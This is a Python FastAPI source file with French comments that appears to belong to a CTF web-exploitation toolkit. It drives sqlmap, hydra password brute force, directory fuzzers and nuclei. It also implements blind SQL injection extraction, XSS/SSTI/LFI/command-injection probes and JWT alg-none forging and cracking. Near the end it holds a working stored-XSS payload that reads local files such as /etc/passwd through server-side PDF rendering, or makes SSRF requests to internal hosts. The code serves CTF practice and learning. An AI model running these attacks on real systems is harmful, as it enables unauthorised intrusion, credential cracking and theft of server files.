"""Outils web pour CTF : recon rapide, fuzzing, sqlmap, et pont optionnel
vers Caido (si lancé en local avec son API activée). Prévu pour cibler les
services fournis par le challenge (host/port/URL de l'énoncé) — pas pour
scanner des cibles tierces.
"""
from __future__ import annotations

import html.parser
import re
import urllib.parse
from pathlib import Path

import httpx
from fastapi import APIRouter, HTTPException
from pydantic import BaseModel

from .. import caido_integration
from .. import challenges_core as core
from .. import web_tools
from ..config import WORDLISTS_DIR, find_rockyou
from ..process_utils import run_cmd, tool_available

router = APIRouter(prefix="/api/web", tags=["web"])

COMMON_WORDLISTS = {
    "dir-medium": str(WORDLISTS_DIR / "Discovery" / "Web-Content" / "directory-list-2.3-medium.txt"),
    "dir-small": str(WORDLISTS_DIR / "Discovery" / "Web-Content" / "directory-list-2.3-small.txt"),
    "common": str(WORDLISTS_DIR / "Discovery" / "Web-Content" / "common.txt"),
    "api-endpoints": str(WORDLISTS_DIR / "Discovery" / "Web-Content" / "api" / "api-endpoints.txt"),
    "subdomains": str(WORDLISTS_DIR / "Discovery" / "DNS" / "subdomains-top1million-5000.txt"),
    "passwords-small": str(WORDLISTS_DIR / "Passwords" / "Common-Credentials" / "best110.txt"),
    "passwords-top100": str(WORDLISTS_DIR / "Passwords" / "Common-Credentials" / "2024-197_most_used_passwords.txt"),
}


@router.get("/wordlists")
def wordlists():
    from pathlib import Path
    return {k: v for k, v in COMMON_WORDLISTS.items() if Path(v).exists()} | (
        {"rockyou": find_rockyou()} if find_rockyou() else {}
    )


class UrlBody(BaseModel):
    url: str
    via_caido: bool = False


@router.post("/recon")
def recon(body: UrlBody):
    """curl -I + whatweb/nikto si dispo : stack détectée, en-têtes, cookies."""
    out = {}
    cmd = ["curl", "-sS", "-i", "-m", "15"]
    if body.via_caido:
        cmd += ["--proxy", caido_integration.get_caido_proxy_url(), "-k"]
    cmd.append(body.url)
    out["headers"] = run_cmd(cmd, timeout=20).stdout
    if tool_available("whatweb"):
        out["whatweb"] = run_cmd(["whatweb", "-a", "3", body.url], timeout=30).stdout
    if body.via_caido:
        out["via_caido"] = caido_integration.get_caido_proxy_url()
    return out


class _FormParser(html.parser.HTMLParser):
    """Extrait les <form> et leurs champs d'une page -- stdlib seulement,
    pas besoin de BeautifulSoup pour ce qu'on en fait ici."""

    def __init__(self):
        super().__init__()
        self.forms: list[dict] = []
        self._cur: dict | None = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "form":
            self._cur = {"action": a.get("action") or "", "method": (a.get("method") or "GET").upper(), "inputs": []}
            self.forms.append(self._cur)
        elif tag in ("input", "textarea", "select") and self._cur is not None:
            name = a.get("name")
            if name:
                self._cur["inputs"].append({"name": name, "type": (a.get("type") or "text").lower(), "value": a.get("value") or ""})

    def handle_endtag(self, tag):
        if tag == "form":
            self._cur = None


_SKIP_INPUT_TYPES = {"submit", "button", "hidden", "image", "reset", "file"}


@router.post("/scan")
async def scan(body: UrlBody):
    """Point d'entrée de l'assistant pas-à-pas : récupère la page et repère
    tout seul les points d'injection plausibles (paramètres de l'URL, champs
    de formulaire) pour éviter d'avoir à construire les gabarits {PAYLOAD} à
    la main. Pas d'IA ici, juste du parsing de page + des règles simples."""
    async with web_tools.make_client(body.via_caido) as client:
        resp, elapsed, err = await web_tools.send_request(client, body.url, "GET")
    if err or resp is None:
        raise HTTPException(400, f"impossible de charger la page: {err}")

    parser = _FormParser()
    try:
        parser.feed(resp.text)
    except Exception:
        pass

    title_m = re.search(r"<title[^>]*>(.*?)</title>", resp.text, re.I | re.S)
    parsed = urllib.parse.urlparse(body.url)
    query_params = list(urllib.parse.parse_qs(parsed.query).keys())

    candidates: list[dict] = []
    for name in query_params:
        url_t = re.sub(rf"([?&]{re.escape(name)}=)[^&]*", r"\1{PAYLOAD}", body.url, count=1)
        candidates.append({
            "id": f"query:{name}", "kind": "paramètre d'URL", "name": name,
            "method": "GET", "url_template": url_t, "data_template": None,
            "description": f"paramètre « {name} » dans l'URL",
        })
    for i, form in enumerate(parser.forms):
        action = urllib.parse.urljoin(body.url, form["action"]) if form["action"] else body.url
        method = form["method"] if form["method"] in ("GET", "POST") else "POST"
        fields = [f for f in form["inputs"] if f["type"] not in _SKIP_INPUT_TYPES]
        for f in fields:
            others = "&".join(f"{o['name']}={o['value']}" for o in form["inputs"] if o is not f)
            if method == "GET":
                sep = "&" if "?" in action else "?"
                url_t = f"{action}{sep}{(others + '&') if others else ''}{f['name']}={{PAYLOAD}}"
                data_t = None
            else:
                url_t = action
                data_t = f"{(others + '&') if others else ''}{f['name']}={{PAYLOAD}}"
            candidates.append({
                "id": f"form{i}:{f['name']}", "kind": f"champ de formulaire ({method})", "name": f["name"],
                "method": method, "url_template": url_t, "data_template": data_t,
                "description": f"champ « {f['name']} » du formulaire #{i + 1} ({method} → {action})",
            })

    return {
        "status": resp.status_code,
        "title": (title_m.group(1).strip() if title_m else None),
        "server": resp.headers.get("server"),
        "powered_by": resp.headers.get("x-powered-by"),
        "forms_count": len(parser.forms),
        "query_params_count": len(query_params),
        "candidates": candidates,
    }


class CustomRequestBody(BaseModel):
    url: str
    method: str = "GET"
    data: str | None = None
    cookie: str | None = None
    headers: dict | None = None  # ex: {"X-Forwarded-For": "127.0.0.1", "User-Agent": "admin"}
    via_caido: bool = False


@router.post("/request")
async def custom_request(body: CustomRequestBody):
    """Envoie une requête avec des en-têtes personnalisés -- beaucoup de
    challenges web basiques (contournement de restriction IP via
    X-Forwarded-For, vérification de User-Agent, Referer, Authorization
    Basic fait à la main...) ne se jouent QUE sur un en-tête, ce que
    Recon/Analyser la page ne permettent pas de personnaliser."""
    async with web_tools.make_client(body.via_caido) as client:
        resp, elapsed, err = await web_tools.send_request(
            client, body.url, body.method, body.data, body.headers, body.cookie
        )
    if err or resp is None:
        raise HTTPException(400, f"requête échouée : {err}")
    flags = re.findall(r"[A-Za-z0-9_]{2,15}\{[^{}\r\n]{2,160}\}", resp.text)
    body_preview = resp.text[:3000]
    return {
        "verdict": f"Flag trouvé : {flags[0]}" if flags else
                   f"Pas de flag en clair dans la réponse (statut {resp.status_code}) -- "
                   "regarde body_preview/response_headers pour un indice (texte qui a changé, "
                   "en-tête inhabituel...).",
        "flag_candidates": flags,
        "status": resp.status_code,
        "elapsed": round(elapsed, 3),
        "response_headers": dict(resp.headers),
        "body_preview": body_preview,
    }


class FuzzBody(BaseModel):
    url: str  # doit contenir FUZZ
    wordlist_key: str = "dir-medium"
    extensions: str | None = None  # ex: "php,txt,html"
    tool: str = "ffuf"  # ffuf | gobuster | feroxbuster
    ctf: str | None = None
    cat: str | None = None
    chall: str | None = None
    via_caido: bool = False


@router.post("/fuzz")
def fuzz(body: FuzzBody):
    wl = COMMON_WORDLISTS.get(body.wordlist_key, body.wordlist_key)
    scans_out = None
    if body.ctf and body.cat and body.chall:
        d = core.challenge_dir(body.ctf, body.cat, body.chall) / "scans"
        d.mkdir(parents=True, exist_ok=True)
        scans_out = d / f"{body.tool}_fuzz.json"
    proxy = caido_integration.get_caido_proxy_url() if body.via_caido else None

    if body.tool == "ffuf":
        cmd = ["ffuf", "-u", body.url, "-w", wl, "-mc", "200,204,301,302,307,401,403"]
        if body.extensions:
            cmd += ["-e", "," + body.extensions.replace(",", ",.")]
        if scans_out:
            cmd += ["-o", str(scans_out), "-of", "json"]
        if proxy:
            cmd += ["-x", proxy, "-k"]
        r = run_cmd(cmd, timeout=180)
    elif body.tool == "gobuster":
        base_url = body.url.split("FUZZ")[0]
        cmd = ["gobuster", "dir", "-u", base_url, "-w", wl, "-q"]
        if body.extensions:
            cmd += ["-x", body.extensions]
        if proxy:
            cmd += ["--proxy", proxy, "-k"]
        r = run_cmd(cmd, timeout=180)
    elif body.tool == "feroxbuster":
        base_url = body.url.split("FUZZ")[0]
        cmd = ["feroxbuster", "-u", base_url, "-w", wl, "--silent"]
        if body.extensions:
            cmd += ["-x", body.extensions]
        if proxy:
            cmd += ["--proxy", proxy, "-k", "--insecure"]
        r = run_cmd(cmd, timeout=180)
    else:
        raise HTTPException(400, "tool doit être ffuf, gobuster ou feroxbuster")
    return {"ok": r.ok, "stdout": r.stdout, "stderr": r.stderr, "scans_file": str(scans_out) if scans_out else None,
            "via_caido": proxy}


class SqlmapBody(BaseModel):
    url: str
    data: str | None = None  # corps POST éventuel
    cookie: str | None = None
    extra_args: list[str] = []
    dump: bool = False
    via_caido: bool = False


@router.post("/sqlmap")
def sqlmap(body: SqlmapBody):
    if not tool_available("sqlmap"):
        raise HTTPException(409, "sqlmap non installé")
    cmd = ["sqlmap", "-u", body.url, "--batch"]
    if body.data:
        cmd += ["--data", body.data]
    if body.cookie:
        cmd += ["--cookie", body.cookie]
    if body.dump:
        cmd += ["--dump"]
    if body.via_caido:
        cmd += [f"--proxy={caido_integration.get_caido_proxy_url()}"]
    cmd += body.extra_args
    r = run_cmd(cmd, timeout=300)
    return {"ok": r.ok, "stdout": r.stdout, "stderr": r.stderr}


@router.post("/nuclei")
def nuclei(body: UrlBody):
    if not tool_available("nuclei"):
        raise HTTPException(409, "nuclei non installé")
    cmd = ["nuclei", "-u", body.url, "-silent"]
    if body.via_caido:
        cmd += ["-proxy", caido_integration.get_caido_proxy_url()]
    r = run_cmd(cmd, timeout=180)
    return {"ok": r.ok, "stdout": r.stdout}


class HydraBody(BaseModel):
    target: str          # host ou url
    service: str         # ssh, ftp, http-post-form, etc.
    user: str | None = None
    userlist: str | None = None
    password_wordlist_key: str = "rockyou"
    extra_args: list[str] = []


@router.post("/hydra")
def hydra(body: HydraBody):
    if not tool_available("hydra"):
        raise HTTPException(409, "hydra non installé")
    pw = find_rockyou() if body.password_wordlist_key == "rockyou" else COMMON_WORDLISTS.get(body.password_wordlist_key)
    if not pw:
        raise HTTPException(409, "wordlist de mots de passe introuvable")
    cmd = ["hydra"]
    if body.user:
        cmd += ["-l", body.user]
    elif body.userlist:
        cmd += ["-L", body.userlist]
    cmd += ["-P", pw]
    # syntaxe moderne "module://host[:port]/chemin" (ex: http-get://host/path) :
    # target porte déjà le module, un `service` séparé serait redondant/faux
    # et ferait planter l'appel (hydra le prendrait pour un 2e target).
    if "://" in body.target:
        cmd += [body.target]
    else:
        cmd += [body.target, body.service]
    cmd += body.extra_args
    r = run_cmd(cmd, timeout=300)
    return {"ok": r.ok, "stdout": r.stdout, "stderr": r.stderr}


# ── Injection SQL aveugle (boolean-based / time-based) ──────────────────
class SqliCalibrateBody(BaseModel):
    url_template: str  # doit contenir {PAYLOAD}
    method: str = "GET"
    data_template: str | None = None
    cookie: str | None = None
    headers: dict | None = None
    true_payload: str
    false_payload: str
    via_caido: bool = False


@router.post("/sqli/calibrate")
async def sqli_calibrate(body: SqliCalibrateBody):
    """Envoie un payload censé être VRAI et un censé être FAUX, puis propose
    un oracle (longueur, statut ou marqueur texte) à réutiliser pour
    l'extraction. Étape manuelle classique avant toute extraction blind."""
    url_t = body.url_template.replace("{PAYLOAD}", body.true_payload)
    url_f = body.url_template.replace("{PAYLOAD}", body.false_payload)
    data_t = body.data_template.replace("{PAYLOAD}", body.true_payload) if body.data_template else None
    data_f = body.data_template.replace("{PAYLOAD}", body.false_payload) if body.data_template else None
    async with web_tools.make_client(body.via_caido) as client:
        resp_t, elapsed_t, err_t = await web_tools.send_request(client, url_t, body.method, data_t, body.headers, body.cookie)
        resp_f, elapsed_f, err_f = await web_tools.send_request(client, url_f, body.method, data_f, body.headers, body.cookie)
    if err_t or err_f:
        raise HTTPException(400, f"erreur requête: {err_t or err_f}")
    len_t, len_f = len(resp_t.text), len(resp_f.text)
    # mots présents dans l'une mais pas l'autre -> candidats de marqueur
    words_t, words_f = set(resp_t.text.split()), set(resp_f.text.split())
    only_in_true = [w for w in (words_t - words_f) if 3 <= len(w) <= 40][:10]
    only_in_false = [w for w in (words_f - words_t) if 3 <= len(w) <= 40][:10]
    suggestion = "length_diff"
    if only_in_true:
        suggestion = "marker_present"
    elif resp_t.status_code != resp_f.status_code:
        suggestion = "status_diff"
    return {
        "true_response": {"status": resp_t.status_code, "length": len_t, "time": elapsed_t},
        "false_response": {"status": resp_f.status_code, "length": len_f, "time": elapsed_f},
        "marker_candidates_true_only": only_in_true,
        "marker_candidates_false_only": only_in_false,
        "suggested_oracle_mode": suggestion,
    }


class SqliExtractBody(BaseModel):
    url_template: str
    method: str = "GET"
    data_template: str | None = None
    cookie: str | None = None
    headers: dict | None = None
    engine: str = "mysql"
    wrapper: str = "int"
    base_value: str = "1"
    query: str = "database()"
    max_length: int = 64
    time_based: bool = False
    time_based_delay: float = 2.0
    request_timeout: float = 10.0
    time_budget_seconds: float = 90.0
    oracle_mode: str = "length_diff"
    true_marker: str | None = None
    true_len: int | None = None
    false_len: int | None = None
    true_status: int | None = None
    time_threshold: float = 3.0
    via_caido: bool = False


@router.post("/sqli/blind-extract")
async def sqli_blind_extract(body: SqliExtractBody):
    """Extraction automatique par dichotomie (longueur puis caractère par
    caractère, recherche binaire sur le code ASCII) — boolean-based ou
    time-based selon `time_based`. Budget de temps borné pour ne jamais
    bloquer indéfiniment ; renvoie le résultat partiel sinon."""
    oracle = web_tools.Oracle(
        mode=body.oracle_mode, true_marker=body.true_marker, true_len=body.true_len,
        false_len=body.false_len, true_status=body.true_status, time_threshold=body.time_threshold,
    )
    progress = await web_tools.blind_extract(
        url_template=body.url_template, method=body.method, data_template=body.data_template,
        headers=body.headers, cookie=body.cookie, oracle=oracle, engine=body.engine,
        wrapper=body.wrapper, base_value=body.base_value, query=body.query,
        max_length=body.max_length, time_based_delay=body.time_based_delay,
        time_based=body.time_based, request_timeout=body.request_timeout,
        time_budget_seconds=body.time_budget_seconds, via_caido=body.via_caido,
    )
    return progress.__dict__


@router.get("/sqli/engines")
def sqli_engines():
    return {
        "engines": list(web_tools.SQL_ENGINES.keys()),
        "wrappers": list(web_tools.BOOLEAN_WRAPPERS.keys()),
    }


# ── Autres injections : XSS / SSTI / LFI / commande / NoSQLi ───────────
class ProbeBody(BaseModel):
    url_template: str  # {PAYLOAD}
    method: str = "GET"
    data_template: str | None = None
    cookie: str | None = None
    headers: dict | None = None
    via_caido: bool = False


@router.post("/xss/test")
async def xss_test(body: ProbeBody):
    results = []
    async with web_tools.make_client(body.via_caido) as client:
        for payload in web_tools.XSS_PAYLOADS:
            url = body.url_template.replace("{PAYLOAD}", payload)
            data = body.data_template.replace("{PAYLOAD}", payload) if body.data_template else None
            resp, elapsed, err = await web_tools.send_request(client, url, body.method, data, body.headers, body.cookie)
            reflected_raw = bool(resp and payload in resp.text)
            results.append({"payload": payload, "reflected_unescaped": reflected_raw, "error": err})
    return {"results": results}


@router.post("/ssti/test")
async def ssti_test(body: ProbeBody):
    results = []
    async with web_tools.make_client(body.via_caido) as client:
        for engine, payload in web_tools.SSTI_POLYGLOTS.items():
            url = body.url_template.replace("{PAYLOAD}", payload)
            data = body.data_template.replace("{PAYLOAD}", payload) if body.data_template else None
            resp, elapsed, err = await web_tools.send_request(client, url, body.method, data, body.headers, body.cookie)
            hit = bool(resp and web_tools.SSTI_EXPECTED in resp.text)
            results.append({"engine": engine, "payload": payload, "evaluated": hit, "error": err})
    return {"results": results}


@router.post("/lfi/test")
async def lfi_test(body: ProbeBody):
    results = []
    async with web_tools.make_client(body.via_caido) as client:
        for payload in web_tools.LFI_PAYLOADS:
            url = body.url_template.replace("{PAYLOAD}", payload)
            data = body.data_template.replace("{PAYLOAD}", payload) if body.data_template else None
            resp, elapsed, err = await web_tools.send_request(client, url, body.method, data, body.headers, body.cookie)
            hits = [m for m in web_tools.LFI_MARKERS if resp and m in resp.text]
            results.append({"payload": payload, "markers_found": hits, "error": err})
    return {"results": results}


class CmdiBody(ProbeBody):
    delay: float = 3.0
    base: str = "127.0.0.1"  # valeur légitime devant l'injection (ex: ping/host, chemin...)
    # beaucoup de points d'injection de commande valident/utilisent la valeur
    # (ex: "ping -c3 <ip>") et un payload seul sans préfixe valide ("; sleep 3")
    # échoue silencieusement avant même d'atteindre l'exec -- vérifié en
    # pratique sur root-me web-serveur/ch54 ("; sleep 3" seul: 0.02s, aucune
    # injection ; "127.0.0.1; sleep 3": +3s, injection confirmée).


@router.post("/cmdi/test")
async def cmdi_test(body: CmdiBody):
    results = []
    async with web_tools.make_client(body.via_caido) as client:
        # ligne de base (valeur légitime seule, sans injection) pour comparer les temps
        base_url = body.url_template.replace("{PAYLOAD}", body.base)
        _, baseline, _ = await web_tools.send_request(client, base_url, body.method,
                                                        body.data_template.replace("{PAYLOAD}", body.base) if body.data_template else None,
                                                        body.headers, body.cookie)
        for tmpl in web_tools.CMDI_PAYLOADS_TIME:
            payload = body.base + tmpl.format(d=int(body.delay))
            url = body.url_template.replace("{PAYLOAD}", payload)
            data = body.data_template.replace("{PAYLOAD}", payload) if body.data_template else None
            resp, elapsed, err = await web_tools.send_request(client, url, body.method, data, body.headers, body.cookie,
                                                                timeout=body.delay + 10)
            likely = elapsed > baseline + body.delay * 0.7
            results.append({"payload": payload, "elapsed": elapsed, "baseline": baseline,
                             "likely_vulnerable": likely, "error": err})
    return {"results": results}


@router.get("/nosqli/payloads")
def nosqli_payloads():
    return {"payloads": web_tools.NOSQLI_PAYLOADS}


# ── JWT ──────────────────────────────────────────────────────────────
class JwtBody(BaseModel):
    token: str


@router.post("/jwt/decode")
def jwt_decode(body: JwtBody):
    try:
        return web_tools.jwt_decode(body.token)
    except Exception as e:
        raise HTTPException(400, str(e))


class JwtForgeBody(BaseModel):
    payload: dict


@router.post("/jwt/forge-alg-none")
def jwt_forge_alg_none(body: JwtForgeBody):
    return {"token": web_tools.jwt_forge_alg_none(body.payload)}


class JwtCrackBody(BaseModel):
    token: str
    wordlist: str | None = None


@router.post("/jwt/crack")
def jwt_crack(body: JwtCrackBody):
    wl = body.wordlist or find_rockyou()
    if not wl:
        raise HTTPException(409, "aucune wordlist trouvée (rockyou.txt absent)")
    try:
        return web_tools.jwt_crack_hs256(body.token, wl)
    except Exception as e:
        raise HTTPException(400, str(e))


# ── Pont Caido ───────────────────────────────────────────────────────────
# Intégration par PROXY HTTP(S) : c'est ainsi que Caido est conçu pour
# recevoir du trafic d'un outil externe (comme Burp). On lit son adresse
# d'écoute réelle dans sa base de config locale (toujours exacte, même si
# changée dans ses paramètres), et on y fait passer les requêtes.
@router.get("/caido/status")
async def caido_status():
    address = caido_integration.get_caido_address()
    reachable = await caido_integration.wait_reachable(timeout_seconds=0.1, interval=0.1)
    return {
        "reachable": reachable,
        "address": address,
        "running_process": caido_integration.is_running(),
        "hint": None if reachable else (
            "Caido tourne mais aucun projet n'est ouvert : ouvre/crée un projet dans sa "
            "fenêtre pour que son proxy démarre." if caido_integration.is_running()
            else "Caido n'est pas lancé — clique « Lier Caido » pour l'ouvrir."
        ),
    }


@router.post("/caido/launch")
async def caido_launch():
    """Lance Caido s'il n'est pas déjà ouvert, puis attend que son proxy
    réponde (jusqu'à ~20s). S'il reste injoignable, c'est très probablement
    qu'aucun projet n'est encore ouvert dans sa fenêtre (étape manuelle,
    une seule fois) — le message le signale clairement plutôt que d'échouer
    silencieusement."""
    already_running = caido_integration.is_running()
    launched = caido_integration.launch() if not already_running else True
    if not launched:
        raise HTTPException(409, "impossible de lancer Caido (binaire introuvable ?)")
    reachable = await caido_integration.wait_reachable(timeout_seconds=20, interval=1.5)
    return {
        "launched": not already_running,
        "already_running": already_running,
        "reachable": reachable,
        "address": caido_integration.get_caido_address(),
        "hint": None if reachable else
                "La fenêtre Caido est ouverte : choisis ou crée un projet dedans pour "
                "démarrer son proxy, puis clique à nouveau sur « Lier Caido ».",
    }


class CaidoSendBody(BaseModel):
    url: str
    method: str = "GET"


@router.post("/caido/send")
async def caido_send(body: CaidoSendBody):
    """Envoie une requête à travers le proxy Caido pour qu'elle apparaisse
    dans son HTTP History."""
    async with web_tools.make_client(via_caido=True) as client:
        resp, elapsed, err = await web_tools.send_request(client, body.url, body.method)
    if err:
        raise HTTPException(502, f"échec via le proxy Caido ({caido_integration.get_caido_proxy_url()}): {err}")
    return {"via": "caido", "proxy": caido_integration.get_caido_proxy_url(),
            "status_code": resp.status_code, "elapsed": elapsed,
            "headers": dict(resp.headers), "body_preview": resp.text[:2000]}


# ── XSS stockée -> lecture de fichier local / SSRF (wkhtmltopdf & co) ────
# Technique générale : un champ stocké (profil, nom, signature...) se
# retrouve injecté SANS échappement dans un document généré côté serveur
# (export PDF, rapport, badge...) par un moteur qui a accès au réseau/disque
# local (wkhtmltopdf avec enable-local-file-access, par ex). Le payload
# s'exécute donc côté SERVEUR au moment du rendu, pas dans le navigateur --
# vérifié en pratique sur root-me web-serveur "What Side" (lecture de
# /etc/passwd et du flag via une XHR synchrone vers file://).
_XSS_FILEREAD_JS = """<div id="xss-pdf-out">no-result</div><script>
try {{
  var x = new XMLHttpRequest();
  x.open("GET", {target_js}, false);
  x.send(null);
  document.getElementById("xss-pdf-out").innerText = "STATUS:" + x.status + "|LEN:" + x.responseText.length + "|DATA:" + x.responseText;
}} catch(e) {{
  document.getElementById("xss-pdf-out").innerText = "ERR:" + e.message;
}}
</script>"""


def _build_xss_chain_payload(lfi_path: str | None, ssrf_url: str | None) -> str:
    import json as _json
    if lfi_path:
        target = "file://" + lfi_path if not lfi_path.startswith("file://") else lfi_path
        return _XSS_FILEREAD_JS.format(target_js=_json.dumps(target))
    # SSRF vers une URL http(s) : une XHR synchrone cross-origin est souvent
    # bloquée par le moteur (CORS), alors qu'un <iframe> affiche la page
    # cible visuellement dans le PDF généré, sans dépendre du JS -- plus
    # fiable pour ce cas, vérifié avec une cible http://127.0.0.1/ réelle.
    return f'<iframe src="{ssrf_url}" width="800" height="1000" style="border:2px solid red"></iframe>'


class XssChainStep(BaseModel):
    method: str = "POST"
    url: str
    data: str | None = None


class XssChainBody(BaseModel):
    steps: list[XssChainStep]
    lfi_path: str | None = None   # ex: /etc/passwd, /flag.txt
    ssrf_url: str | None = None   # ex: http://127.0.0.1/admin
    via_caido: bool = False


@router.post("/xss-chain-read")
async def xss_chain_read(body: XssChainBody):
    """Rejoue une suite de requêtes (ex: inscription avec le payload dans un
    champ de profil, connexion, déclenchement de l'export) en gardant les
    cookies d'une étape à l'autre, puis analyse la dernière réponse (PDF ou
    HTML) à la recherche du contenu lu et d'un flag."""
    if not body.lfi_path and not body.ssrf_url:
        raise HTTPException(400, "donne lfi_path (lecture d'un fichier local) ou ssrf_url (requête serveur vers une autre cible)")
    if not body.steps:
        raise HTTPException(400, "au moins une étape -- ex: inscription avec {XSS_PAYLOAD} dans un champ, puis génération du document")
    payload = _build_xss_chain_payload(body.lfi_path, body.ssrf_url)
    # le payload contient &, =, quotes, retours à la ligne -- il doit être
    # encodé en query-string avant d'atterrir dans une URL ou un corps
    # x-www-form-urlencoded, sinon il casse les autres champs de la requête
    # (vérifié : sans ça, "firstname=<script>...&..." tronque le champ au
    # premier "&" du payload et le script n'est jamais stocké en entier).
    payload_encoded = urllib.parse.quote_plus(payload)

    results = []
    last_resp = None
    async with web_tools.make_client(body.via_caido) as client:
        for step in body.steps:
            url = step.url.replace("{XSS_PAYLOAD}", payload_encoded)
            data = step.data.replace("{XSS_PAYLOAD}", payload_encoded) if step.data else None
            resp, elapsed, err = await web_tools.send_request(client, url, step.method, data, None, None)
            results.append({"url": url[:200], "status": resp.status_code if resp else None, "error": err})
            if resp is not None:
                last_resp = resp

    if last_resp is None:
        raise HTTPException(400, "aucune réponse reçue -- vérifie les URLs des étapes")

    raw = last_resp.content
    content_type = last_resp.headers.get("content-type", "")
    extracted = None
    if raw[:4] == b"%PDF" or "pdf" in content_type:
        import tempfile
        with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
            f.write(raw)
            tmp_path = f.name
        try:
            if tool_available("pdftotext"):
                r = run_cmd(["pdftotext", "-layout", tmp_path, "-"], timeout=20)
                extracted = r.stdout
        finally:
            Path(tmp_path).unlink(missing_ok=True)
    else:
        extracted = last_resp.text

    extracted = extracted or ""
    flags = re.findall(r"[A-Za-z0-9_]{2,15}\{[^{}\r\n]{2,160}\}", extracted)
    xhr_match = re.search(r"STATUS:(-?\d+)\|LEN:(\d+)\|DATA:(.*)", extracted, re.S)

    if flags:
        verdict = f"Flag trouvé : {flags[0]}"
    elif xhr_match:
        status, length, data_read = xhr_match.groups()
        if status == "0" and int(length) > 0:
            verdict = f"Lecture réussie ({length} octets) -- regarde file_content/extracted_text."
        else:
            verdict = (f"La requête s'est faite (status {status}) mais sans contenu lisible -- "
                       "chemin inexistant, accès refusé, ou le champ n'est en fait pas injectable.")
    else:
        verdict = "Pas de flag ni de résultat de lecture détecté automatiquement -- regarde extracted_text en entier."

    return {
        "verdict": verdict,
        "payload_used": payload,
        "steps": results,
        "flag_candidates": flags,
        "file_content": xhr_match.group(3) if xhr_match else None,
        "extracted_text": extracted[:5000],
    }
